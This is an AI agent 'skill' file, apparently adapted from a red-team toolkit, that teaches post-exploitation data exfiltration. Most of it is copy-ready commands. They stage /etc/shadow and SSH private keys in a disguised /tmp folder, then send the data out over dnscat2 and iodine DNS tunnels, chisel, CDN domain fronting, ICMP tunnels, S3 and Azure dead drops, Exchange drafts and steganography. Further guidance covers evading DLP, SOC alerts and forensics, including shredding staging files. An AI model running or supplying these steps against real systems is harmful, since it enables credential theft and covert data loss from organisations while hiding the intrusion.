---
name: offensive-data-exfiltration
description: 'Extracts data from compromised environments through covert and overt channels
  during authorized red-team engagements. Covers DNS tunneling (dnscat2, iodine, dns2tcp,
  PacketWhisper), HTTPS tunneling and domain fronting via CDN, ICMP tunneling (icmpsh,
  ptunnel-ng), cloud dead drops (S3 presigned URLs, Azure Blob SAS tokens, GCS signed URLs),
  email exfiltration (SMTP, EWS, draft method), steganography (image LSB, audio, document
  metadata), and covert timing/header channels. Includes pre-exfil staging (compression,
  AES-256 encryption, chunking, SHA-256 manifest), channel selection by egress posture, and
  rate matching to evade DLP and network monitoring. Use when you have post-exploitation
  access and need to move data out of a target environment within an authorized scope.
  Activates for data exfiltration, DNS tunnel, domain fronting, ICMP tunnel, cloud dead drop,
  steganography, covert channel, staging, dnscat2, iodine, chisel, and presigned URL.

  '
domain: cybersecurity
subdomain: post-exploitation
tags:
- exfiltration
- DNS-tunnel
- domain-fronting
- ICMP-tunnel
- steganography
- covert-channel
- cloud-dead-drop
- dnscat2
- iodine
- chisel
- ATT&CK-T1048
- ATT&CK-T1041
- ATT&CK-T1567
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1048
- T1048.003
- T1041
- T1567.002
- T1029
- T1030
- T1001.002
- T1132
related_skills:
- offensive-lateral-movement
- offensive-persistence
- offensive-network-attacks
---
# Offensive: Data Exfiltration

## When to Use

Use this skill when you hold post-exploitation access and the engagement scope explicitly
permits data exfiltration. Your objective is to move target data — credentials, documents,
database dumps — out of the environment through a channel the defender's DLP, NDR, and proxy
stack either cannot see or cannot distinguish from legitimate traffic.

Channel selection depends entirely on egress posture:

- **Only port 53 open** — DNS tunneling (slow, stealthy if rate-matched to baseline).
- **Web traffic allowed** — HTTPS via chisel/stunnel or domain fronting (fastest, blends).
- **ICMP allowed** — ptunnel-ng or icmpsh (low bandwidth; good for creds and keys).
- **Cloud SaaS accessible** — presigned URL dead drops (no tools needed on target).
- **Email client present** — SMTP, EWS, or the draft method (no outbound network evidence).
- **Extreme monitoring** — steganography or timing channels (bits/second; near-undetectable).

**Authorization:** exfiltration often generates the strongest contractual scrutiny. Confirm
that exfil is in scope, document every file moved, encrypt everything in transit, and
securely delete staging artifacts when done.

## Prerequisites

- AES-256 encryption capability on the target (OpenSSL, PyCryptodome, or .NET).
- A receiving server or cloud bucket you control, reachable from the target.
- For DNS: an authoritative NS record delegating a subdomain to your server.
- For HTTPS: chisel or stunnel binaries, optionally a CDN-fronted endpoint.
- For OOB-only: PacketWhisper (no server infrastructure needed).

## The Exfil Gate (read first — non-negotiable)

**Sending data out is not a finding. Demonstrating that sensitive data left the perimeter
undetected, within scope, with proof of receipt, IS a finding.**

**NOT proof of exfiltration:**
- A DNS query containing encoded data that you never decoded on the receiving end —
  you cannot prove it arrived intact.
- An upload to a cloud bucket with no SHA-256 verification — partial or corrupt transfers
  inflate the claim.
- Moving a file between two machines on the same subnet — that is lateral movement, not
  exfiltration.

**IS proof of exfiltration:**
- A SHA-256-matched file on your receiver that matches the source on the target, with
  timestamps and channel documented.
- A cracked credential set or decrypted document on your receiver proving the content
  survived transit intact.
- Evidence the DLP/proxy did not alert (or did — both outcomes are reportable).

## Workflow

### Step 1 — Stage and encrypt
Collect, compress, encrypt, chunk, and manifest before touching any channel:
```bash
mkdir -p /tmp/.cache/updates
cp /etc/shadow /home/*/.ssh/id_rsa /tmp/.cache/updates/ 2>/dev/null
tar czf /tmp/.cache/updates/pkg.tar.gz -C /tmp/.cache/updates .
openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/.cache/updates/pkg.tar.gz \
    -out /tmp/.cache/updates/pkg.enc -pass pass:EngagementKey
split -b 65536 /tmp/.cache/updates/pkg.enc /tmp/.cache/updates/chunk_
sha256sum /tmp/.cache/updates/chunk_* > /tmp/.cache/updates/manifest.sha256
```

### Step 2 — DNS exfiltration (port 53 only)
```bash
# Server — delegate exfil.yourdomain.com NS to your server first
ruby dnscat2.rb exfil.yourdomain.com --secret=YourSharedSecret

# Client on target
./dnscat --dns=domain:exfil.yourdomain.com --secret=YourSharedSecret
# In server console: session -i 1 → download /tmp/.cache/updates/pkg.enc /loot/pkg.enc
```
```bash
# iodine — full IP tunnel over DNS
iodined -f -c -P ExfilPassword 10.0.0.1 tunnel.yourdomain.com   # server
iodine -f -P ExfilPassword tunnel.yourdomain.com                 # client → creates dns0
scp /tmp/.cache/updates/pkg.enc attacker@10.0.0.1:/loot/
```
Use PacketWhisper when you have no authoritative NS — it encodes data as DNS queries
captured from a PCAP on the receiving side:
`python3 packetwhisper.py --mode transmit --file pkg.enc --cipher_num 1`

### Step 3 — HTTPS tunneling / domain fronting
```bash
# chisel reverse SOCKS (blends as HTTPS to the proxy)
chisel server --port 8443 --reverse --tls-key server.key --tls-cert server.crt   # receiver
chisel client https://receiver:8443 R:socks                                       # target
curl --socks5 127.0.0.1:1080 -X PUT -T /tmp/.cache/updates/pkg.enc http://collector/upload
```
```bash
# Domain fronting via CDN — outer SNI is a benign CDN domain
curl -s -H "Host: your-collection.azureedge.net" \
    --data-binary @/tmp/.cache/updates/pkg.enc https://legitimate-cdn.azureedge.net/upload
```

### Step 4 — ICMP tunneling (keys/creds only — low bandwidth)
```bash
# ptunnel-ng
ptunnel-ng -r0.0.0.0 -R22                              # server (receiver)
ptunnel-ng -p receiver_ip -l 2222 -r 127.0.0.1 -R 22   # client (target)
scp -P 2222 /tmp/.cache/updates/pkg.enc attacker@127.0.0.1:/loot/
```
Keep ICMP payloads under 64 bytes to match standard ping profiles.

### Step 5 — Cloud dead drops (no tools on target)
```bash
# S3 presigned URL — receiver generates, target just curls
curl -X PUT -T /tmp/.cache/updates/pkg.enc \
    "https://bucket.s3.amazonaws.com/drop/pkg.enc?X-Amz-Algorithm=AWS4-HMAC-SHA256&..."
```
```powershell
# Azure Blob SAS token from Windows
$sas = "?sv=2023-01-03&ss=b&srt=o&sp=w&se=2026-09-17T00:00:00Z&sig=..."
Invoke-RestMethod -Uri "https://exfilacct.blob.core.windows.net/drops/pkg.enc$sas" `
    -Method PUT -Headers @{"x-ms-blob-type"="BlockBlob"} -InFile "C:\staged\pkg.enc"
```
Presigned URLs need no credentials on the target. Rotate buckets between drops.

### Step 6 — Email and steganography (alternative channels)
```python
# Draft method — no email transits the network, no sent-mail evidence
from exchangelib import Account, Credentials, Message
account = Account("user@corp.com", credentials=Credentials("user@corp.com", "pass"), autodiscover=True)
Message(account=account, subject="", body=data_b64, is_draft=True).save(account.drafts)
```
```bash
# Steganography — embed encrypted payload in a JPEG carrier
steghide embed -cf carrier.jpg -ef pkg.enc -p "Pass" -f
# Transfer the image through any permitted channel (email, Slack, web upload)
```

### Step 7 — Verify receipt and clean up
```bash
# On receiver — verify integrity
sha256sum /loot/pkg.enc   # compare to manifest.sha256 from Step 1

# On target — destroy staging
shred -u /tmp/.cache/updates/chunk_* /tmp/.cache/updates/pkg.* 2>/dev/null
rm -rf /tmp/.cache/updates
```

## Channel Selection Reference

| Egress posture | Channel | Tool | Throughput | Stealth |
|----------------|---------|------|------------|---------|
| Port 53 only | DNS tunnel | dnscat2, iodine | ~10 KB/s | High (if rate-matched) |
| Port 53, no infra | DNS query encoding | PacketWhisper | ~1 KB/s | High |
| Web allowed | HTTPS | chisel, curl | MB/s | Medium (blends) |
| CDN-fronted | Domain fronting | curl + CDN header | MB/s | High |
| Ping allowed | ICMP | ptunnel-ng | ~5 KB/s | Medium |
| Cloud SaaS | Dead drop | presigned URL | MB/s | High (normal API call) |
| Email access | SMTP/draft | smtplib, exchangelib | Varies | High (draft = no transit) |
| Heavy DPI | Steganography | steghide + carrier | KB/s | Very high |
| Extreme monitoring | Timing channel | Custom Python | bits/s | Near-undetectable |

## Validation Gate (before reporting)

1. **What did you actually extract?** Show the decrypted file on your receiver with a matching
   SHA-256 from the source manifest. Partial transfers are partial findings.
2. **What does the victim lose?** Credentials (lateral access), PII (regulatory breach),
   intellectual property — state the impact class, not just "data was exfiltrated."
3. **Reproducible from scratch in scope?** Another operator can replicate the staging,
   encryption, channel setup, and transfer from the documented steps. The target system is
   still reachable and the channel is still open (or was, at the time documented).

## Key Concepts

| Term | Definition |
|------|-----------|
| **DNS tunneling** | Encodes data in DNS queries/responses; works when only port 53 is open |
| **Domain fronting** | Uses a CDN's shared TLS certificate; outer SNI is benign, inner Host header is attacker-controlled |
| **Dead drop** | A cloud object (S3/Blob/GCS) with a time-limited presigned URL; no creds on target |
| **Steganography** | Hides data in a carrier file (image, audio, document) without visibly altering it |
| **Covert channel** | Encodes data in protocol fields not designed for it (IP ID, HTTP headers, packet timing) |
| **Data staging** | Collecting, compressing, encrypting, and chunking data before exfiltration |

## Tools & Systems

- **dnscat2** — encrypted DNS tunnel with file transfer, interactive shell
- **iodine** — full IP-over-DNS tunnel creating a virtual network interface
- **dns2tcp** — TCP-over-DNS tunnel for SSH, HTTP, or arbitrary ports
- **PacketWhisper** — DNS exfil requiring no authoritative server (PCAP-based)
- **chisel** — HTTP/HTTPS tunnel with SOCKS5 support and TLS
- **ptunnel-ng** — TCP-over-ICMP tunnel
- **steghide** — JPEG/BMP steganographic embedding and extraction
- **OpenSSL** — AES-256 file encryption for pre-exfil staging

## Common Pitfalls

- **Exfiltrating plaintext.** Always encrypt before transit — even if the channel is encrypted,
  the receiver's disk is evidence. AES-256 minimum.
- **Bursting DNS queries.** A sudden spike of TXT queries to a newly seen domain triggers every
  SOC alert. Rate-match to the network's baseline DNS volume.
- **Forgetting the manifest.** Without SHA-256 verification, you cannot prove the data arrived
  intact. A corrupt file is not a valid finding.
- **Using curl's default TLS fingerprint.** JA3 fingerprinting flags curl instantly. Use a
  browser-matching TLS stack or domain fronting to blend.
- **Leaving staging directories.** Forensic analysts check /tmp, %TEMP%, and known tool drop
  paths. Shred and remove everything before moving on.
- **Trusting a single channel.** If DNS is your primary, stage a fallback (HTTPS or dead drop)
  before you need it — channels get blocked mid-engagement.

## Related Skills & Chains

- **offensive-lateral-movement** — you must reach the data before you can exfiltrate it;
  pivoting through the network gets you to high-value hosts.
- **offensive-persistence** — maintain access long enough for slow-drip exfil over days.
- **offensive-network-attacks** — ARP/DNS poisoning can redirect traffic through your listener
  for passive credential capture without explicit exfil tooling.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research on DNS tunneling (Dietrich, 2017), domain fronting (Fifield et al., 2015), and MITRE
ATT&CK Exfiltration tactic (TA0010).*
